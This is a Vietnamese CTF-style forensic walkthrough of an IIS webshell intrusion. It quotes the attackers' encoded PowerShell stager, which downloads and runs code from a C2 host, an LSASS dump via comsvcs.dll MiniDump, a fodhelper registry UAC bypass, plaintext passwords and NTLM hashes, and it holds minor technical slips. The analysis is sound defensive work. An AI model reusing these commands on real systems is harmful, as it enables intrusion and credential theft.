# Hollow Service



### Scenario:

```

A Windows 10 workstation hosting an internal IIS application was flagged after unusual process creation activity originating from the IIS worker process. The endpoint was isolated, and a KAPE triage collection was taken before shutdown.

Reconstruct the intrusion from the collected artifacts: IIS access, webshell upload and rename, PowerShell execution, token impersonation, UAC bypass activity, LSASS dumping, and local credential findings.
```

1. **What source IP address was used for the attacker's IIS requests?**

Check qua phần log của IIS bên trong C:\inetpub\Logs\LogFiles\W3SVC1\..log

Bên trong mình sẽ nhận thấy ip của IIS là: `192.168.100.31` bởi vì format ghi log của IIS là sẽ ghi ip của server phía sau của timestamp còn ip source thực hiện truy cập đến sẽ được ghi phía sau method và yêu cầu truy cập được ghi trong log.

Khi đọc tiếp log file thì mình sẽ thấy được attacker liên tục gửi method Get về file `upload.aspx` và bị trả về 404 liên tục, đây là kĩ thuật recon để thực hiện tải về file `upload.aspx` khi đó nếu mình chỉnh sửa được logic file này cho phép thực thi lệnh và post nó lên lại cho server, thì server sẽ coi đây là logic của web server mới được chỉnh sửa, và thực hiện logic upload bên trong `upload.aspx` dẫn đến server ở đây trở thành 1 webshell

Và ip thực hiện hành động recon đó chính là `192.168.100.2`

1. **What IIS substatus code was returned when the threat actor first probed /internalapp/upload.aspx?**

Substatus code ở đây diễn tả chi tiết cho cho status code phía trước, ở đây lần đầu mà attacker thực hiện thao tác recon nó trả về 404.3 -> báo hiệu lại từ server là file tồn tại nhưng kh có quyền truy cập

-> 404 3

Nhưng sau đó khi mình thực hiện check bên trong security.evtx thì mình có thể thấy được 1 user khác bắt đầu logon thành công vào, đây là user hệ thống được logon theo type 4 (user thực hiện các tác vụ của schedule task - `svcapp` dùng để chạy các tiến trình của ứng dung web).

1. **What is the full filesystem path where the webshell was initially saved?**

Mình biết được bên trong log thì nó được lưu bên trong `\\internalapp\\uploads\\shell.aspx` nên mình thực hiện parse file `$MFT` và xem đường dẫn chính xác đầy đủ của file shell.aspx được lưu ở đâu trong hệ thống

-> C:\inetpub\internalapp\uploads\shell.aspx

1. **The webshell was renamed after the initial upload. What name was it given?**

Thực hiện parse file `$J` ra để xem sự thay đổi của file shell.aspx là biết:

Bên trong file csv khi parse, mình sẽ thấy phần info shell.aspx được rename lại thành `**status.aspx`**

-> status.aspx

1. **What is the full decoded PowerShell command passed through the webshell?**

Bên trong log mình sẽ thấy attacker sau khi post file `upload.aspx` sau khi chỉnh sửa lên server thì đã thực hiện inject 1 lệnh powershell bị encode base64 lên server:

```

2026-05-16 10:47:55 192.168.100.31 GET /internalapp/status.aspx cmd=powershell+-nop+-sta+-w+hidden+-enc+SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwA0ADYALgAxADAAMQAuADEAOAA5AC4AMgAyADQALwBzAHYAYwAnACkAKQA%3d 80 - 192.168.100.2 curl/8.15.0 - 404 0 0 21
```

Khi thực hiện decode ra thì mình có được lệnh sau:

```

**IEX ((new-object net.webclient).downloadstring('<http://46.101.189.224/svc>'))**
```

Attacker thực hiện tải về 1 file từ c2 server, và thực thi ngay không ghi xuống disk

1. **What is the C2 IP address the stager connects to?**

-> 46.101.189.224

1. **What Windows account ran the IIS worker process at the time of the intrusion?**

Ở đây thì mình tìm qua một số artifact event log ghi lại Windows Account chạy IIS tiến trình worker khi hệ thống đang bị xâm nhập, thì mình cần kết hợp nhiều dữ kiện với nhau

Security Log: mình check 4624 mình thấy ngay thời điểm hệ thống bị xâm nhập thì có 1 tài khoản vừa logon vào đó là account `svcapp`
Sysmon Log: Khi tiến trình IIS worker chạy, thì sẽ spawn ra file `w3wp.exe` -> và khi kiểm tra event id này thì mình mới phát hiện được tài khoản này còn call đến cmd.exe để chạy lệnh whoami, trong đúng thời điểm hệ thống đang bị xâm nhập

-> DESKTOP-B36HA4E\svcapp

1. **What privilege held by that account enabled escalation to SYSTEM?**

Thực hiện trace theo timeline mà account `svcapp` logon thì mình thấy được, ngay sau khi login thành công được ghi trong event id `4624`, thì sau đó account này lại được log lại them 1 event id 4672 (Special Logon) - Với Priviledge: SeImpersonatePrivilege -> Quyền này cho phép 1 tiến trình có thể mạo danh dùng access token của các tài khoản khác cho phép thực hiện các hành động đã được config sẳn, và đây là quyền thường được gắn vào các user hệ thống của Windows trong dịch vụ IIS. Quyền này cho phép 1 account có thể leo thang đặc quyền khi hệ thống cho phép sử dung access token của account khác kể cả Admin / System.

1. **An executable was created in C:\Windows\Temp\ after the PowerShell stager request. What tool does VirusTotal identify it as?**

Mình tiếp tục phân tích file parse của $MFT, search đường dẫn `\Windows\Temp` khi đó thì mình sẽ tìm thấy 1 số file mà attacker thực hiện trong quá trình tấn công

C:\Windows\Temp\MicrosoftEdgeUpdate.exe
C:\Windows\Temp\lsass.dmp

Thì ở đây chỉ có file `MicrosoftEdgeUpdate.exe` là 1 file thực thi thôi, và mỗi file được thực thi trên disk, thì nó đều để lại artifact bên trong hive amcache - artifact lưu lại toàn bộ các file đã thực thi trong 1 máy Windows, đồng thời lưu cả hash sha1 của file thực thi đấy:

-> Khi đó mình sẽ lấy được hash của file `MicrosoftEdgeUpdate.exe`: 188098b9caf3bc4d1b68dcad50d2e1cbd2e9d519

Thì sau khi lấy được hash thì mình có thể đem lên virustotal để identify danh tính của con malware này, khi đó mình sẽ có được thông tin nó là 1 con PrintSpoofer

Malware family PrintSpoofer: là loại mã độc thường được dùng để leo thang đặc quyền trong hệ thống Windows local, nó lợi dung vào các tài khoản dịch vụ thường có quyền SeImpersonatePrivilege, khi đó các tài khoản này connect tới các name pipe của attacker để thực hiện leo thang đặc quyền

-> PrintSpoofer

1. **What registry key was modified for the UAC bypass attempt?**

Tôi đã thực hiện lấy ra toàn bộ 2 file NTUSER.DAT và Usrclass.dat của toàn bộ 3 user, và trong registry explorer tôi parse file Usrclass.dat của cả 3 user thì chỉ có Joe là có nhiều registry key bên trong Usrclass.dat, nhưng không 1 user nào có reg key: `HKCU\Software\Classes\ms-settings\shell\open\command`, và khi tôi check hive SOFTWARE thì bên trong reg value đó cũng không có giá trị gì liên quan đến modified reg value to bypass UAC, nên tội thực hiện research 1 só cách khác như:
HKCU\Software\Classes\msfile\shell\open\command -> không có giá trị gì nó chỉ thực hiện modified process mmc.exe -> thì đây là process legit của windows để chạy các khung giao diện cho bộ công cụ của windows
HKLM\Software\Microsoft\Windows\CurrentVersion\Policies: cũng không có giá trị gì bên trong

Theo hint là `Look for per-user registry changes during the intrusion.`, thì nó chỉ nằm gọn bên trong các sự thay đổi của registry từng users trong quá trình tấn công, mà hive Usrclass.dat của cả 2 users `svcapp` và `jsmith` thì không có gì chỉ có mỗi `joe` là nhiều reg key, nhưng nó chưa giúp ích gì.

Ở đây thì trước khi mình tiếp tục làm, thì mình di tìm hiểu khái niệm intergrity của 1 process là gì, và UAC bypass có tác dụng để làm gì:

Trước tiên thì mình cần tìm hiểu qua trước về khái niệm Mandatory intergrity control (MIC) nó là 1 cơ chế trong windows dùng để phân bổ các mức độ tin cậy (intergrity level) của mỗi process và khả năng truy cập vào các tài nguyên quan trọng trong hệ thống như thế nào.

Thông thường Mandatory Intergrity Control sẽ có 5 mức level intergrity:

- Untrusted: Mức độ thấp nhất và không được phép truy cập tài nguyên nào trong windows
- Low: mức thấp của 1 process sẽ được truy cập vào 1 số application và tài nguyên khác nhưng bị hạn chế nhiều
- Medium: Mức độ trung bình và thông thường của các process như (Chrome, Notepad,..)
- High: tương đương với việc mở powershell ở quyền administrator
- System: Mức độ cao nhất trong hệ thống và có toàn quyền bên trong hệ thống

Thì việc phân chia các cấp độ intergrity thế này để tránh việc một User với quyền administrator khi vô tình bị dính mã độc ở các process với quyền thấp như Chrome, và các tiến trình thông dụng khác không thể ghi và thực thi mã độc vào bên trong các tài nguyên hệ thống để tránh ảnh hưởng lớn đến hệ thống.

Chính cơ chế hạn chế process ở medium intergrity (hay còn gọi là mức intergrity thấp) có quyền truy cập và ghi vào các tài nguyên ở quyền (high / system intergrity) trong account administrator gọi là User Account Control (UAC), với mỗi một lần truy cập vào tài nguyên ở mức intergrity cao hơn nó sẽ hiện ra 1 UAC prompt (yêu cầu người dùng ấn vào Yes/No) để cho phép tiến trình đó có quyền được ghi hay không.

Thì các loại malware khi đã thực hiện drop một loader hay stealer xuống hệ thống nó cần có các quyền cao trong hệ thống để có thể dump ra các tài nguyên có giá trị trong hệ thống -> từ đó sinh ra khái niệm bypass UAC. Thì sẽ có nhiều cách bypass UAC và nó cũng được mitre ATT&CK đánh dấu 1 kỹ thuật riêng với id T1548.002 Bypass User Account Control.

Thông thường, khi attacker muốn thao túng registry để bypass UAC, sẽ thực hiện chỉnh sửa giá trị của key: `HKCU\Software\Classes\ms-settings\Shell\Open\Command`, 2 giá trị cần chú ý là:
- Default
- DelegateExecute

Sau đó, khi mà giá trị registry của command đã bị thao túng, bên trong thực tế tình huống của lab này, là giá trị `Default` đã bị thao túng để gọi đến cmd.exe. Thì thông thường để thực hiện leo quyền khi thao túng registry các bước cho đến việc chỉnh sửa registry vẫn chưa đạt được mục đích leo quyền. Mà uac bypass chỉ thực sự xảy ra khi attacker đã thực hiện gọi them 1 tiến trình khác gọi là `fodhelper.exe` - tiến trình dùng để chỉnh sửa các cấu hình tính năng (features bên trong windows), và thông thường nó để thực hiện mở giao diện quản lý tính năng này, nó thường được kết hợp Windows Shell với Uri protocol handler (ms-settings - chính là registry key bên trong path reg value ban nãy).

> Tại sao lại sử dụng tiến trình fodhelper.exe này để thực hiện cho quá trình UAC bypass là bởi vì, bên trong fodhelper.exe có 1 cơ chế gọi là `auto-Elevation` cho phép nâng intergrity cho 1 process được gọi 1 cách tự động. Tức là nó có thể khiến cho 1 process với medium intergrity có thể chạy với high intergrity - Ngang với việc chạy powershell với quyền administrator.
> 

tức là ở đây khi chạy tiến trình fodhelper.exe, thì để mở giao diện quản lý của nó thì windows cần kết hợp giữa windows shell và Uri Protocol (ms-settings). Và mặc định khi mà giá trị `\ms-settings\Shell\Open\Command` đã bị chỉnh sửa với giá trị default là gọi đến process cmd.exe. Nghĩa là Registry Handler để `ms-settings:openfeatures` (khi mở fodhelper.exe) chạy,  thì khi đó fodhelper.exe chạy -> gọi đến Windows Sehll và Uri Protocol (ms-settings) -> Trong registry handler cho ms-settings -> value default open bị thao túng để chạy cmd.exe -> cmd.exe được chạy trong ngữ cảnh của `fodhelper.exe` với high intergrity.

Qua đây mình có thể biết được cách detect của cơ chế này, đầu tiên mình dùng công cụ Recmd để xác định giá trị của key name `\ms-settings\Shell\Open\Command`:

```
        Key path: ms-settings\Shell\Open\command
        Last write time: 2026-05-16 10:58:55.3119123

        Subkey count: 0
        Values count: 2

        ------------ Value #0 ------------
        Name: (default) (RegSz)
        Data: cmd.exe (Slack: 00-00-00-00)

        ------------ Value #1 ------------
        Name: DelegateExecute (RegSz)
        Data:
```

Giá trị default khi windows shell yêu cầu mở `ms-settings`, Windows xác định handler tương ứng trong `Shell\Open\` nhưng Registry handler đã bị thao túng để chạy cmd.exe. Ở đây mình có them timestamp cho lần sửa registry value này diễn ra vào lúc `10:58:55`, giờ mình tiếp tục kiểm tra timestamp fodhelper.exe được chạy và ghi lại trong prefetch.

```
Run Time	Executable Name
2026-05-16 10:58:56	\VOLUME{01dcce2ce083b5b1-94e0b374}\WINDOWS\SYSTEM32\FODHELPER.EXE
2026-05-16 10:58:55	\VOLUME{01dcce2ce083b5b1-94e0b374}\WINDOWS\SYSTEM32\REG.EXE
```

Lúc `10:58:55` tiến trinh reg.exe được gọi để chỉnh sửa default value của registry handler, sau đó thì lúc `10:58:56` fodhelper.exe được chạy để cmd.exe được chạy trong ngữ cảnh high intergrity sau khi đã thao túng được luồng thực thi của fodhelper.exe. Đây gọi là kĩ thuật `Execution Flow Hijacking`

-> HKCU\Software\Classes\ms-settings\Shell\Open\Command

1. **Which non-built-in local user account has no password set?**

Mình có check trong ConsoleHost.txt của `PSreadline`, thì mình thấy được attacker đã set password cho 3 users:

```
net user Administrator S3cur3Admin! /active:yes
net user svcapp Serv1ceP@ss! /add
net user jsmith JSmith2024! /add
```

Và users còn lại duy nhất chưa được đề cập đến là joe. Đây là giả định của mình, còn nếu biết được rõ rang hơn thì nên sử dung công cụ `impacket-secretdumps` để dump toàn bộ LSASS của máy để xem

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0fb36bd736cd7d0bade164fa63fbe95c:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:150d66ac4de439685067cfa46afa4b64:::
Joe:1001:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
svcapp:1002:aad3b435b51404eeaad3b435b51404ee:b2d2067922988992de2e1270ec203699:::
jsmith:1003:aad3b435b51404eeaad3b435b51404ee:8d6dac2d255c49012c84b70407af0910:::
```

Ngồi crack NTLMv2 thôi là được cho từng users

1. **What is the full command line used to dump LSASS memory?**

Mình ngồi check powershell read line có thông tin gì khong, Sysmon event log id 10 (drop file - sau khi file dmp được tạo) và id 11 (process lsass.exe) được chạy,        nhưng mình vẫn không tìm được thông tin gì hữu ích và có liên quan đến cmdline được thực hiện để dump credentials. Artifact duy nhất hiện tại mình có là file `lsass.dmp` được tạo lúc `11:00:51`

Khi thực hiện phân tích tiếp việc tạo 1 process để dump lsass, mình liên hệ với 1 artifact dễ tìm ra nhất trong $MFT là file `lsass.dmp`, và thực hiện google search 1 chút về cách dump memory của lsass. Thì mình tìm được 1 chain kỹ thuật dump và nó lợi dung hoàn toàn các tiến trình và thư viện có sẳn trong Windows để thực hiện.

Đầu tiên nó gọi đến tiến trình `rundll32.exe` -> tiến trình này thực hiện mục đích là gọi đến thư viện cụ thể và gọi đến 1 hàm cụ thể bên trong thư viện đó.
Và để dump memory của 1 process trong Windows, thì thư viện được gọi là comsvcs.dll -> Bên trong thư viện này có hàm `MiniDump()` cho phép thực hiện hành động WriteMemoryDump để trích xuất dữ lieu trong memory của tiến trình lsass.exe
Cuối cùng là drop xuống 1 file `.dmp` mà mình tìm được trong `MFT`

Giờ đi sâu vào các artifact, thì đầu tiên cần kiểm tra tiến trình được tạo tại thời điểm trước khi file `dmp` được drop xuống, mình xét 2 event id là (id 1 - eventlog Sysmon và id 4688 - eventlog Security), thì bên trong Sysmon, mình không thu thập được gì.

Nhưng bên trong Security thì mình có được toàn bộ full command line thực hiện hành động này tại đúng thời điểm trước khi file dmp được drop xuống disk vào lúc (11:00:51)

```
Process Information:
	New Process ID:		0x61c
	New Process Name:	C:\Windows\System32\rundll32.exe
	Token Elevation Type:	TokenElevationTypeDefault (1)
	Mandatory Label:	Mandatory Label\System Mandatory Level
	Creator Process ID:	0x1ba4
	Creator Process Name:	C:\Windows\System32\cmd.exe
	Process Command Line:	rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 708 C:\Windows\Temp\lsass.dmp full
```

Log này được ghi lại vào lúc (11:00:50) đúng 1s trước khi file dmp được tạo. Trong đây nó create process rundll32.exe để thực hiện gọi đến thư viện `comsvcs.dll` để gọi hàm `MiniDump` cho việc dump memory của lsass và drop xuống `%TEMP%`.

Trong prefetch cũng ghi lại artifact liên quan đến process `rundll32.exe` được create:

```
Run Time	Executable Name
2026-05-16 11:00:50	\VOLUME{01dcce2ce083b5b1-94e0b374}\WINDOWS\SYSTEM32\RUNDLL32.EXE
```

-> full commandline thực hiện là: rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 708 C:\Windows\Temp\lsass.dmp full

1. **What MITRE ATT&CK sub-technique describes the mechanism of the identified privilege escalation tool?**

Attacker ở bước drop xuống PrintSpoofer đã thực hiện sử dung quyền của user local account `svcapp` để có được quyền `SeImpersonatePrivilege` cho phép sử dung access token của hệ thống để thực hiện các bước kỹ thuật tấn công phía sau.

Thì trên MITREE ATT&CK, có định nghĩa về kĩ thuật `Access Token Manipulation: Token Impersonate/Theft` được gán với sub-technique là T1134.001

Trích xuất theo đúng nguyên văn trên MITTRE ATT&CK:

```
Adversaries may duplicate then impersonate another user's existing token to escalate privileges and bypass access controls. For example, an adversary can duplicate an existing token using DuplicateToken or DuplicateTokenEx.[1] The token can then be used with ImpersonateLoggedOnUser to allow the calling thread to impersonate a logged on user's security context, or with SetThreadToken to assign the impersonated token to a thread.

An adversary may perform Token Impersonation/Theft when they have a specific, existing process they want to assign the duplicated token to. For example, this may be useful for when the target user has a non-network logon session on the system.

When an adversary would instead use a duplicated token to create a new process rather than attaching to an existing process, they can additionally Create Process with Token using CreateProcessWithTokenW or CreateProcessAsUserW. Token Impersonation/Theft is also distinct from Make and Impersonate Token in that it refers to duplicating an existing token, rather than creating a new one.
```
